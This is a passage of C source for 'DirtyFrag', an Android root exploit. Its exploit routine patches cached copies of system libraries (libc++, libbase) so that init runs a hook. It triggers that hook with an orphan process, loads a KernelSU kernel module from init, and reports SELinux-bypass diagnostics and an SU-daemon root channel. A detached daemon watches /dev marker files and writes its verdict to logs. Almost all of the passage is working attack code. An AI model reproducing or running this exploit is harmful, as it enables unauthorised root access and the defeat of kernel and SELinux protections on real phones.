 * Catches workers that die instantly or cannot create /dev markers. */
static int g_pid_base = 0;
static int g_fork_count = 0;
static char g_forks[6144];
static size_t g_forks_n = 0;
static void scan_init_forks(void) {
    DIR *d = opendir("/proc");
    if (!d) return;
    struct dirent *e;
    while ((e = readdir(d)) != NULL) {
        if (e->d_name[0] < '1' || e->d_name[0] > '9') continue;
        int pid = atoi(e->d_name);
        if (pid <= g_pid_base) continue;
        char pp[64]; char line[512];
        int ppid = -1; char comm[64] = "?";
        snprintf(pp, sizeof(pp), "/proc/%d/stat", pid);
        FILE *f = fopen(pp, "r");
        if (f) {
            if (fgets(line, sizeof(line), f)) {
                char *l = strchr(line, '(');
                char *r = strrchr(line, ')');
                if (l && r && r > l) {
                    size_t n = (size_t)(r - l - 1); if (n > 63) n = 63;
                    memcpy(comm, l + 1, n); comm[n] = 0;
                    int st; sscanf(r + 2, "%d %d", &st, &ppid);
                }
            }
            fclose(f);
        }
        if (ppid == 1) {
            g_fork_count++;
            int n = snprintf(g_forks + g_forks_n, sizeof(g_forks) - g_forks_n,
                             "init forked pid %d (%s)\n", pid, comm);
            if (n > 0 && g_forks_n < sizeof(g_forks) - 96) g_forks_n += (size_t)n;
            dlog2("init forked pid %d (%s)", pid, comm);
        }
    }
    closedir(d);
}
static void init_pid_base(void) {
    DIR *d = opendir("/proc");
    if (!d) return;
    struct dirent *e;
    while ((e = readdir(d)) != NULL) {
        if (e->d_name[0] < '1' || e->d_name[0] > '9') continue;
        int pid = atoi(e->d_name);
        if (pid > g_pid_base) g_pid_base = pid;
    }
    closedir(d);
    dlog2("fork observer armed, pid baseline %d", g_pid_base);
}

/* kko liveness: /proc/modules (if readable) or its control nodes */
static int kko_in_modules(void) {
    FILE *f = fopen("/proc/modules", "r");
    if (f) {
        char l[512]; int r = 0;
        while (fgets(l, sizeof(l), f))
            if (strncmp(l, "kko", 3) == 0 || strncmp(l, "ksu", 3) == 0) { r = 1; break; }
        fclose(f);
        return r;
    }
    return 0;
}
/* r15: append the testimony INTO the app's own report file, so the log the
 * user uploads carries the daemon's view automatically (the /data mirror is
 * unreachable on Android 16 - this closes the data hole for good). */
static void append_testimony_to_app_log(const char *tbuf, size_t o) {
    DIR *d = opendir(kLogDir);
    if (!d) return;
    struct dirent *e; char best[512]; long best_m = -1; best[0] = 0;
    struct stat st;
    while ((e = readdir(d)) != NULL) {
        if (e->d_name[0] == '.') continue;
        if (!strcmp(e->d_name, "daemon.log") || !strcmp(e->d_name, "daemon.pid")) continue;
        char pth[1024];
        snprintf(pth, sizeof(pth), "%s/%s", kLogDir, e->d_name);
        if (stat(pth, &st) != 0 || !S_ISREG(st.st_mode)) continue;
        if (st.st_size < 64) continue;
        if (st.st_mtime > best_m) { best_m = (long)st.st_mtime; snprintf(best, sizeof(best), "%s", pth); }
    }
    closedir(d);
    if (!best[0]) return;
    FILE *f = fopen(best, "a");
    if (!f) return;
    fputs("\n=== DAEMON TESTIMONY (auto-attached, r15) ===\n", f);
    fwrite(tbuf, 1, o, f);
    fputs("\n=== end of daemon testimony ===\n", f);
    fclose(f);
}

/* the detached watcher: survives app death, heartbeats, verdict to log files */
static int daemon_watch(void) {
    setsid();
    time_t t0 = time(NULL);
    struct stat st;
    dlog2_open();
    dlog2("=== DirtyFrag trigger-daemon (patched, detached, pid %d) ===", (int)getpid());
    int seen[DFMK_N]; memset(seen, 0, sizeof(seen));
    int saw_df = 0, saw_dfi0 = 0, saw_dfi1 = 0, saw_dfi2 = 0;
    int saw_dfi0_logged = 0;
    int saw_dfm0 = 0, saw_dfh = 0, saw_dft1 = 0, saw_dfs0 = 0, saw_dfn1 = 0;
    int saw_dfw0 = 0, saw_dfw1 = 0, saw_dfw2 = 0, saw_dfw3 = 0, saw_dfe1 = 0;
    int saw_dfe2 = 0;
    int kko_live = 0;
    char devscan[8192]; size_t ds = 0; devscan[0] = 0;
    int last_hb = -1;
    init_pid_base();
    for (int sec = 0; sec < 300; sec++) {
        scan_init_forks();
        kko_live |= kko_in_modules();
        if (access("/dev/ksu", F_OK) == 0 || access("/proc/ksu", F_OK) == 0) kko_live = 1;
        for (int q = 0; q < 4; q++) {
            usleep(250000);
            for (size_t j = 0; j < DFMK_N; j++) {
                if (seen[j]) continue;
                /* r17: access() eyes - stat() is getattr-denied for apps on /dev/df* */
                if (access(df_markers[j].path, F_OK) != 0) continue;
                seen[j] = 1;
                dlog2("%s", df_markers[j].msg);
                { ssize_t pw = write(g_dlog_d >= 0 ? g_dlog_d : g_dlog_a, "", 0); (void)pw; }
                if (!strcmp(df_markers[j].path, "/dev/df"))   saw_df = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfM0")) saw_dfm0 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfH"))  saw_dfh = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfT1")) saw_dft1 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfS0")) saw_dfs0 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfN1")) saw_dfn1 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfI0")) saw_dfi0 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfI1")) saw_dfi1 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfI2")) saw_dfi2 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfW0")) saw_dfw0 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfW1")) saw_dfw1 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfW2")) saw_dfw2 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfW3")) saw_dfw3 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfE1")) saw_dfe1 = 1;
                if (!strcmp(df_markers[j].path, "/dev/dfE2")) saw_dfe2 = 1;
                if (saw_dfi0 && !saw_dfi0_logged) {
                    saw_dfi0_logged = 1;
                    dlog2("*** finit_module returned 0 - kernel is initializing the module NOW ***");
                }
                if (kko_live) {
                    dlog2("***SUCCESS*** KKO MODULE IS LIVE - open KernelSU manager");
                    goto out;
                }
            }
        }
        DIR *d = opendir("/dev");
        if (d) {
            struct dirent *e;
            while ((e = readdir(d)) != NULL) {
                if (strncmp(e->d_name, "df", 2) != 0 && strncmp(e->d_name, "ksu", 3) != 0) continue;
                char p[64];
                snprintf(p, sizeof(p), "/dev/%s", e->d_name);
                if (stat(p, &st) != 0 || st.st_mtime < t0 - 2) continue;
                int known = 0;
                for (size_t j = 0; j < DFMK_N; j++)
                    if (!strcmp(df_markers[j].path, p)) { known = 1; break; }
                if (known) continue;
                if (ds < sizeof(devscan) - 64) {
                    int n = snprintf(devscan + ds, sizeof(devscan) - ds, "devscan: %s (fresh)\n", p);
                    if (n > 0) ds += (size_t)n;
                }
                dlog2("devscan: %s (fresh)", p);
            }
            closedir(d);
        }
        if (sec == 10 && getppid() == 1) {
            dlog2("parent died before the trigger - daemon firing it NOW");
            (void)createOrphanProcess();
            dlog2("trigger fired BY DAEMON (orphan created)");
        }
        if (sec % 30 == 0 && sec != last_hb) {
            last_hb = sec;
            dlog2("[daemon] alive, watching for root markers... %ds/300s", sec);
        }
    }
    {
        char tbuf[8192]; size_t o = 0;
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "\n=== trigger-daemon testimony (auto-attached) ===\n");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "watch: 300s, hook-fired: %s\n", saw_df ? "YES" : "NO");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "markers fresh: dfM0=%d dfH=%d df=%d dfS0=%d dfI0=%d dfI1=%d dfI2=%d dfN1=%d dfW0=%d dfW1=%d dfW2=%d dfW3=%d dfE1=%d dfE2=%d\n",
            saw_dfm0, saw_dfh, saw_df, saw_dfs0, saw_dfi0, saw_dfi1, saw_dfi2, saw_dfn1,
            saw_dfw0, saw_dfw1, saw_dfw2, saw_dfw3, saw_dfe1, saw_dfe2);
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "init forks observed: %d\n", g_fork_count);
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "%s", g_forks_n ? g_forks : "(no init forks observed)\n");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "kko live: %s\n", kko_live ? "YES" : "no");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "vehicles: vendor-insmod=%s system-insmod=%s\n",
            access("/vendor/bin/insmod", F_OK) == 0 ? "OK" : "MISSING",
            access("/system/bin/insmod", F_OK) == 0 ? "OK" : "MISSING");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "%s", ds ? devscan : "devscan: (no fresh unknown df* markers)\n");
        if (saw_dfw3)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: SU-DAEMON LIVE (abstract @anomia.sud) - root channel open. Connect: adb shell, then /data/local/tmp/sudc I (identity) or sudc Manomia-root-LIVE (mark). The module road is closed by policy; this daemon is the road.\n");
        if (saw_dfe1)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: daemon socket setup FAILED (socket/bind/listen) - send this log\n");
        if (saw_dfe2)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: the CLONE inside init FAILED (ret<0) - dfE2 stamped; send this log\n");
        if (saw_dfw2 && !saw_dfw3 && !saw_dfe1)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: daemon alive but socket never reached LISTENING - inspect dfE1\n");
        if (saw_dfw0 && !saw_dfw2 && !saw_dfw1)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: spawn attempted, daemon never reached its first instructions - the clone did not survive; send this log\n");
        if (saw_dfi0 && !kko_live)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: finit_module returned 0 but the module is not live - module init failed kernel-side (dmesg will show why)\n");
        if (saw_dfi1 && access("/dev/dfS1", F_OK) != 0)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: module_load denied from init even AFTER dyntransition to vendor_modprobe - next round: SELinux vector rework\n");
        if (saw_dfi1 && access("/dev/dfS1", F_OK) == 0)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: setcon AND module_load both denied - policy hardened; next round targets the policy check path itself\n");
        if (saw_dfi2)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: finit failed with unexpected errno - send this log\n");
        if (saw_dfn1)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: module file open FAILED inside init - ko_target path issue\n");
        if (saw_dft1)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: PRIME SUSPECT CONFIRMED - init logs from a NON-MAIN thread; the tid==1 gate rejects every fire. Next round: drop the tid gate\n");
        if (saw_dfm0 && !saw_dfh && !saw_dft1 && !saw_df)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: hook executes but neither gate rejected nor mutex appeared - impossible state, send this log\n");
        if (!saw_dfm0)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: hook site NEVER EXECUTED - the trigger/trampoline failed upstream of the payload (stale boot? mutex from an earlier run? check reboot state)\n");
        if (saw_df && !saw_dfi0 && !saw_dfi1 && !saw_dfi2 && saw_dfs0)
            o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "diagnosis: setcon attempted but no finit result marker - execution stopped mid-loader, send this log\n");
        o += (size_t)snprintf(tbuf + o, sizeof(tbuf) - o, "=== end of daemon testimony ===\n");
        dlog2("%s", tbuf);
        {
            int mf = open("/storage/emulated/0/Download/df-daemon.log", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0644);
            if (mf >= 0) {
                ssize_t wr = write(mf, tbuf, o);
                (void)wr;
                close(mf);
            }
        }
    }
out:
    unlink("/storage/emulated/0/Android/data/df.root/files/.trigger-parent");
    return 0;
}

static int exploit(void) {
    printf("\n=== DirtyFrag 1.18-patched-r26 engine (r9s HZK2; restart code: none) ===\n");
    printf("\n=== exploit (patching files) ===\n");
    prewarm_pagecache();

    int rc = 3;
    if (patch_helper()) goto done;
    if (access("/dev/df", F_OK) == 0) {
        printf("\n=== STALE MUTEX ===\n");
        printf("/dev/df already exists from an earlier run this boot\n");
        printf("one payload per boot: the trigger cannot fire again until reboot\n");
        printf("reboot the phone, then run once more\n");
        rc = 1;
        goto done;
    }
    if (patch_ko()) goto done;
    int hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(500000);
    
    printf("\n=== init  ===\n");
    rc = 2;
    /* v14 patch layer: detached daemon arms BEFORE the trigger (survives app death) */
    daemon_takeover();
    {
        int dpid = (int)syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
        if (dpid == 0) _exit(daemon_watch());
        if (dpid < 0) printf("daemon: fork failed (%s) - inline watch only\n", strerror(errno));
        else printf("trigger daemon armed (patched, session-detached, pid %d)\n", dpid);
        FILE *pf = fopen("/data/user_de/0/df.root/files/logs/daemon.pid", "w");
        if (pf) { fprintf(pf, "%d\n", dpid); fclose(pf); }
    }

    /* r17 PRE-TRIGGER CHECK (access(): search-only, PROVEN to work from apps
     * where stat/getattr on /dev/df* is DENIED - 14 logs of stat-blindness) */
    if (access("/dev/df", F_OK) == 0)
        printf("pre-trigger /dev/df: PRESENT (stale! previous fire this boot - markers of THIS run are unreliable)\n");
    else
        printf("pre-trigger /dev/df: absent (fresh - anything that appears now is THIS run)\n");

    createOrphanProcess();

    int seen[DFMK_N]; memset(seen, 0, sizeof(seen));
    int saw_dfi0 = 0;
    printf("\n=== init ===\n");
    printf("* TRUE 300s marker watch begins (r17 access()-eyes)\n");

    for (int elapsed = 0; elapsed < 300000; elapsed += 10) {
        usleep(10000);
        if (kko_in_modules()) {
            rc = 0;
            printf("***SUCCESS*** KKO MODULE IS LIVE IN /proc/modules - open KernelSU manager\n");
            goto done;
        }
        for (size_t j = 0; j < DFMK_N; j++) {
            if (seen[j]) continue;
            /* r17: access(F_OK) - stat/getattr on /dev/df* is DENIED to apps
             * (the 14-log blindness); access() is proven to work. */
            if (access(df_markers[j].path, F_OK) != 0) continue;
            seen[j] = 1;
            printf("MARKER: %s\n", df_markers[j].msg);
            fflush(stdout);
            if (!strcmp(df_markers[j].path, "/dev/dfI0")) saw_dfi0 = 1;
            if (!strcmp(df_markers[j].path, "/dev/dfI0") || !strcmp(df_markers[j].path, "/dev/df")) {
                if (saw_dfi0) {
                    rc = 0;
                    printf("***SUCCESS*** FINIT SUCCEEDED - MODULE LOADED BY INIT\n");
                    printf("module is loaded; root shows in KernelSU manager\n");
                    goto done;
                }
            }
        }
    }
    printf("timeout: 300s watch ended\n");
    if (access("/dev/df", F_OK) == 0 && !saw_dfi0)
        printf("r17 verdict: /dev/df EXISTS but no loader markers were seen - hook fired; loader result unknown; check Download/df-daemon.log + KernelSU manager\n");
    else if (!saw_dfi0)
        printf("r17 verdict: no markers seen at all - if /dev/df appears LATER the fire was late; keep the app open and re-check\n");
    printf("daemon verdict/testimony: /data/user_de/0/df.root/files/logs/daemon.log\n");
done:
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0) return 2;
    int rc = exploit();
    cleanup();
    return rc;
}
